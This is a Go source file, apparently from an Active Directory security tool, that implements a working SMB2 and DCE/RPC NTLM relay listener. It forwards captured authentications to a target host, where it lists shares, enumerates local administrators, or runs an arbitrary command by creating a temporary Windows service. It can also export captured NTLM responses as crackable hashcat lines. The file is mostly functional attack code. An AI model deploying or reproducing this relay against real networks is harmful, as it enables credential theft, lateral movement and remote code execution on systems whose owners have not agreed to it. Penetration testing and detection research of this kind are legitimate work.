package smb

import (
	"fmt"
	"net"
	"strings"
	"sync"
	"time"

	"github.com/TheManticoreProject/Manticore/crypto/spnego"
	ms_samr "github.com/TheManticoreProject/Manticore/network/dcerpc/ms-protocols/ms-samr"
	ms_scmr "github.com/TheManticoreProject/Manticore/network/dcerpc/ms-protocols/ms-scmr"
	mssrvs "github.com/TheManticoreProject/Manticore/network/dcerpc/ms-protocols/ms-srvs"
	"github.com/TheManticoreProject/Manticore/network/dcerpc/syntax"
	dcerpcclient "github.com/TheManticoreProject/Manticore/network/dcerpc/v5/client"
	"github.com/TheManticoreProject/Manticore/network/dcerpc/v5/transport"
	smb2transport "github.com/TheManticoreProject/Manticore/network/dcerpc/v5/transport/smb2"
	"github.com/TheManticoreProject/Manticore/network/dcerpc/v5/transport/tcp"
	smbtransport "github.com/TheManticoreProject/Manticore/network/smb/common/transport"
	smb1server "github.com/TheManticoreProject/Manticore/network/smb/smb_v10/server"
	smb2client "github.com/TheManticoreProject/Manticore/network/smb/smb_v20/client"
	smb2server "github.com/TheManticoreProject/Manticore/network/smb/smb_v20/server"
	"github.com/TheManticoreProject/Manticore/windows/guid"

	"github.com/Ganron007/AD-IOE/internal/adapters/rpc/epm"
)

// RelayEvent is one relay attempt recorded by the sensor.
type RelayEvent struct {
	Timestamp   time.Time `json:"timestamp"`
	Client      string    `json:"client"`
	Identity    string    `json:"identity"`
	Action      string    `json:"action"`
	Result      string    `json:"result"`
	Error       string    `json:"error,omitempty"`
	HashcatLine string    `json:"hashcat_line,omitempty"`
	HashcatMode int       `json:"hashcat_mode,omitempty"`
}

// RelayOptions configures an SMB2 NTLM relay listener.
type RelayOptions struct {
	ListenAddr string
	TargetHost string
	TargetPort int
	Action     string // shares, exec, local-admins
	Command    string
	OnEvent    func(RelayEvent)
	// Transport selects SMB2 session relay (default) or DCE/RPC relay.
	Transport      string
	RPCPort        int
	InterfaceUUID  string
	InterfaceMajor uint16
	InterfaceMinor uint16
	Opnum          uint16
	Stub           []byte
	// DialTimeout bounds the outbound SMB2 transport connect/negotiate. Zero
	// applies a 10 second default; negative disables the bound.
	DialTimeout time.Duration
	// AuthorizePort, when set, revalidates the selected RPC target port before
	// the outbound DCE/RPC connection is opened.
	AuthorizePort func(host string, port int) error
	// NoDedup disables per-relay deduplication of (domain, username, target)
	// attempts. By default duplicate identities are not relayed twice.
	NoDedup bool
	// ServiceName is the temporary Windows service created by the exec action;
	// default AdioeRelay. Manticore's CreateAndRun removes it after execution.
	ServiceName string
	// ExportHashes includes crackable NTLM hashcat 5500/5600 lines on emitted
	// RelayEvents using Manticore's Credential.Hashcat. Off by default.
	ExportHashes bool
}

var resolveEPM = epm.ResolveTCP

// Relay is a running SMB2 relay listener.
type Relay struct {
	server    *smb2server.Server
	listener  smbtransport.Listener
	errCh     chan error
	done      chan struct{}
	closeOnce sync.Once
	statesMu  sync.Mutex
	states    map[*spnego.AcceptContext]*relayState
	dedupMu   sync.Mutex
	dedup     map[string]bool
	noDedup   bool
}

// Err reports runtime listener errors.
func (r *Relay) Err() <-chan error {
	if r == nil {
		return nil
	}
	return r.errCh
}

// Close stops the relay listener and closes all tracked outbound targets.
func (r *Relay) Close() error {
	if r == nil {
		return nil
	}
	var err error
	r.closeOnce.Do(func() {
		close(r.done)
		if r.server != nil {
			err = r.server.Close()
		} else if r.listener != nil {
			err = r.listener.Close()
		}
		r.statesMu.Lock()
		states := r.states
		r.states = map[*spnego.AcceptContext]*relayState{}
		r.statesMu.Unlock()
		for _, st := range states {
			closeRelayState(st)
		}
	})
	return err
}

type relayState struct {
	mu      sync.Mutex
	target  *smb2client.Client
	rpc     *dcerpcclient.Client
	sid     uint64
	created time.Time
}

func closeRelayState(st *relayState) {
	if st == nil {
		return
	}
	st.mu.Lock()
	target, rpcTarget := st.target, st.rpc
	st.target, st.rpc = nil, nil
	st.mu.Unlock()
	if target != nil {
		_ = target.Disconnect()
	}
	if rpcTarget != nil {
		_ = rpcTarget.Close()
	}
}

func (r *Relay) dropState(accept *spnego.AcceptContext, state *relayState) {
	r.statesMu.Lock()
	if r.states[accept] == state {
		delete(r.states, accept)
	}
	r.statesMu.Unlock()
	closeRelayState(state)
}

// duplicateAttempt records (domain, username, target) and reports whether the
// tuple was already attempted. When NoDedup is set it always returns false.
func (r *Relay) duplicateAttempt(domain, username, target string) bool {
	if r == nil || r.noDedup {
		return false
	}
	key := strings.ToLower(strings.TrimSpace(domain)) + `\` + strings.ToLower(strings.TrimSpace(username)) + "@" + strings.ToLower(strings.TrimSpace(target))
	r.dedupMu.Lock()
	defer r.dedupMu.Unlock()
	if r.dedup == nil {
		r.dedup = map[string]bool{}
	}
	if r.dedup[key] {
		return true
	}
	r.dedup[key] = true
	return false
}

func (r *Relay) reapIdle(cutoff time.Duration) {
	ticker := time.NewTicker(15 * time.Second)
	defer ticker.Stop()
	for {
		select {
		case <-r.done:
			return
		case <-ticker.C:
			now := time.Now()
			var stale []*relayState
			r.statesMu.Lock()
			for accept, st := range r.states {
				if now.Sub(st.created) > cutoff {
					delete(r.states, accept)
					stale = append(stale, st)
				}
			}
			r.statesMu.Unlock()
			for _, st := range stale {
				closeRelayState(st)
			}
		}
	}
}

// StartRelay starts an SMB2 server whose NTLM exchange is relayed to a target.
func StartRelay(opts RelayOptions) (*Relay, error) {
	if opts.ListenAddr == "" || opts.TargetHost == "" {
		return nil, fmt.Errorf("smb: relay listen address and target host are required")
	}
	if opts.TargetPort == 0 {
		opts.TargetPort = 445
	}
	if opts.Transport == "" {
		opts.Transport = "smb"
	}
	if opts.Transport != "smb" && opts.Transport != "rpc" {
		return nil, fmt.Errorf("smb: relay transport must be smb or rpc")
	}
	if opts.Transport == "smb" {
		switch opts.Action {
		case "shares", "exec", "local-admins":
		default:
			return nil, fmt.Errorf("smb: unsupported relay action %q", opts.Action)
		}
		if opts.Action == "exec" && strings.TrimSpace(opts.Command) == "" {
			return nil, fmt.Errorf("smb: relay exec requires a command")
		}
	} else {
		if opts.RPCPort == 0 {
			opts.RPCPort = 135
		}
		if strings.TrimSpace(opts.InterfaceUUID) == "" {
			return nil, fmt.Errorf("smb: RPC relay requires --uuid")
		}
		if _, err := guid.FromFormatD(opts.InterfaceUUID); err != nil {
			return nil, fmt.Errorf("smb: invalid RPC interface UUID: %w", err)
		}
	}
	targetIP := net.ParseIP(opts.TargetHost)
	if targetIP == nil {
		return nil, fmt.Errorf("smb: relay target must be a literal IP")
	}
	listener, err := smbtransport.ListenTCP(opts.ListenAddr)
	if err != nil {
		return nil, err
	}
	relay := &Relay{
		listener: listener,
		errCh:    make(chan error, 1),
		done:     make(chan struct{}),
		states:   map[*spnego.AcceptContext]*relayState{},
		dedup:    map[string]bool{},
		noDedup:  opts.NoDedup,
	}
	targetPort := opts.TargetPort
	if opts.Transport == "rpc" {
		targetPort = opts.RPCPort
	}
	targetLabel := net.JoinHostPort(opts.TargetHost, fmt.Sprint(targetPort))
	serviceName := strings.TrimSpace(opts.ServiceName)
	if serviceName == "" {
		serviceName = "AdioeRelay"
	}
	emit := func(client, identity, result, errText, hashLine string, hashMode int) {
		if opts.OnEvent != nil {
			opts.OnEvent(RelayEvent{Timestamp: time.Now().UTC(), Client: client, Identity: identity, Action: opts.Action, Result: result, Error: errText, HashcatLine: hashLine, HashcatMode: hashMode})
		}
	}
	srv, err := smb2server.NewServer(smb2server.Config{
		ServerName: "RELAY", DomainName: "LAB", AllowGuest: false, AllowAnonymous: false,
		OnAcceptContext: func(accept *spnego.AcceptContext) {
			state := &relayState{created: time.Now()}
			relay.statesMu.Lock()
			relay.states[accept] = state
			relay.statesMu.Unlock()
			accept.ChallengeProvider = func(negotiate []byte) ([]byte, error) {
				framed, err := spnego.CreateNegTokenInit(negotiate)
				if err != nil {
					return nil, err
				}
				if opts.Transport == "rpc" {
					g, _ := guid.FromFormatD(opts.InterfaceUUID)
					sid := syntax.SyntaxID{UUID: *g, MajorVersion: opts.InterfaceMajor, MinorVersion: opts.InterfaceMinor}
					port, err := resolveRelayRPCPort(opts)
					if err != nil {
						relay.dropState(accept, state)
						return nil, err
					}
					tr := tcp.New(opts.TargetHost, port)
					tr.SetTimeout(10 * time.Second)
					target := dcerpcclient.NewClient(tr)
					challenge, err := target.BindRelayNegotiate(sid, framed)
					if err != nil {
						relay.dropState(accept, state)
						return nil, err
					}
					state.mu.Lock()
					old := state.rpc
					state.rpc = target
					state.mu.Unlock()
					if old != nil {
						_ = old.Close()
					}
					return spnego.ExtractNTLMToken(challenge)
				}
				target := newRelaySMB2Target(targetIP, opts.TargetPort, opts.DialTimeout)
				if err := target.Connect(targetIP, opts.TargetPort); err != nil {
					relay.dropState(accept, state)
					return nil, err
				}
				challenge, sid, err := target.SessionSetupNegotiateBlob(framed)
				if err != nil {
					_ = target.Disconnect()
					relay.dropState(accept, state)
					return nil, err
				}
				state.mu.Lock()
				old := state.target
				state.target, state.sid = target, sid
				state.mu.Unlock()
				if old != nil {
					_ = old.Disconnect()
				}
				return spnego.ExtractNTLMToken(challenge)
			}
			accept.CredentialLookup = func(domain, username string) ([16]byte, bool) {
				defer relay.dropState(accept, state)
				state.mu.Lock()
				target, rpcTarget, sid := state.target, state.rpc, state.sid
				state.mu.Unlock()
				identity := domain + "\\" + username
				if relay.duplicateAttempt(domain, username, targetLabel) {
					emit("", identity, "duplicate skipped", "", "", 0)
					return [16]byte{}, false
				}
				hashLine, hashMode := "", 0
				if opts.ExportHashes && accept.Authenticate != nil {
					_, _, workstation := accept.Identity()
					cred := smb1server.Credential{
						Time: time.Now(), RemoteAddr: nil,
						Domain: domain, Username: username, Workstation: workstation,
						ServerChallenge: accept.ServerChallenge,
						LmResponse:      accept.Authenticate.LmChallengeResponse,
						NtResponse:      accept.Authenticate.NtChallengeResponse,
					}
					if line, mode, err := cred.Hashcat(); err == nil {
						hashLine, hashMode = line, mode
					}
				}
				if opts.Transport == "rpc" {
					if rpcTarget == nil {
						return [16]byte{}, false
					}
					if err := rpcTarget.BindRelayAuthenticate(accept.RawAuthenticateToken); err != nil {
						emit("", identity, "authentication failed", err.Error(), hashLine, hashMode)
						return [16]byte{}, false
					}
					resp, err := rpcTarget.Call(opts.Opnum, opts.Stub)
					if err != nil {
						emit("", identity, "RPC call failed", err.Error(), hashLine, hashMode)
					} else {
						emit("", identity, fmt.Sprintf("RPC opnum %d returned %d bytes", opts.Opnum, len(resp)), "", hashLine, hashMode)
					}
					return [16]byte{}, false
				}
				if target == nil {
					return [16]byte{}, false
				}
				if err := target.SessionSetupAuthenticateBlob(sid, accept.RawAuthenticateToken); err != nil {
					emit("", identity, "authentication failed", err.Error(), hashLine, hashMode)
					return [16]byte{}, false
				}
				result, err := performRelayAction(target, opts.Action, opts.Command, serviceName)
				if err != nil {
					emit("", identity, "action failed", err.Error(), hashLine, hashMode)
				} else {
					emit("", identity, result, "", hashLine, hashMode)
				}
				return [16]byte{}, false
			}
		},
	})
	if err != nil {
		_ = listener.Close()
		return nil, err
	}
	relay.server = srv
	go func() {
		if err := srv.Serve(listener); err != nil {
			select {
			case relay.errCh <- err:
			default:
			}
		}
	}()
	go relay.reapIdle(60 * time.Second)
	return relay, nil
}

// newRelaySMB2Target builds an SMB2 client over a transport whose connect and
// negotiate are bounded by timeout (10 seconds when zero).
func newRelaySMB2Target(host net.IP, port int, timeout time.Duration) *smb2client.Client {
	if timeout == 0 {
		timeout = 10 * time.Second
	}
	tr := smbtransport.NewTransport("tcp")
	if timeout > 0 {
		tr.SetTimeout(timeout)
	}
	return smb2client.NewFromTransport(tr, host, port)
}

type relayPipeDialer struct {
	target *smb2client.Client
}

func (d relayPipeDialer) RPCTransport(pipe string) (transport.Transport, error) {
	return smb2transport.New(d.target, pipe), nil
}

func performRelayAction(target *smb2client.Client, action, command, serviceName string) (string, error) {
	switch action {
	case "shares":
		if err := target.TreeConnect("IPC$"); err != nil {
			return "", err
		}
		shares, err := mssrvs.New(relayPipeDialer{target}).ListShares()
		if err != nil {
			return "", err
		}
		return fmt.Sprintf("relayed share enumeration returned %d shares", len(shares)), nil
	case "local-admins":
		if err := target.TreeConnect("IPC$"); err != nil {
			return "", err
		}
		sam := ms_samr.New(relayPipeDialer{target})
		if err := sam.Connect(); err != nil {
			return "", err
		}
		defer sam.Close()
		sids, err := sam.LocalAliasMembers(544)
		if err != nil {
			return "", err
		}
		return fmt.Sprintf("relayed local-admins enumeration returned %d SIDs", len(sids)), nil
	case "exec":
		if err := target.TreeConnect("IPC$"); err != nil {
			return "", err
		}
		scm := ms_scmr.New(relayPipeDialer{target})
		if err := scm.Connect(); err != nil {
			return "", err
		}
		defer scm.Close()
		if strings.TrimSpace(serviceName) == "" {
			serviceName = "AdioeRelay"
		}
		if err := scm.CreateAndRun(serviceName, command); err != nil {
			return "", err
		}
		return fmt.Sprintf("relayed service execution completed (%s removed)", serviceName), nil
	}
	return "", fmt.Errorf("unsupported relay action")
}

func resolveRelayRPCPort(opts RelayOptions) (int, error) {
	port := opts.RPCPort
	if port == 0 {
		port = epm.EndpointMapperPort
	}
	if port == epm.EndpointMapperPort {
		resolved, err := resolveEPM(opts.TargetHost, port, opts.InterfaceUUID, opts.InterfaceMajor, opts.InterfaceMinor, 10*time.Second)
		if err != nil {
			return 0, fmt.Errorf("smb: resolve RPC relay endpoint: %w", err)
		}
		port = resolved
	}
	if opts.AuthorizePort != nil {
		if err := opts.AuthorizePort(opts.TargetHost, port); err != nil {
			return 0, err
		}
	}
	return port, nil
}
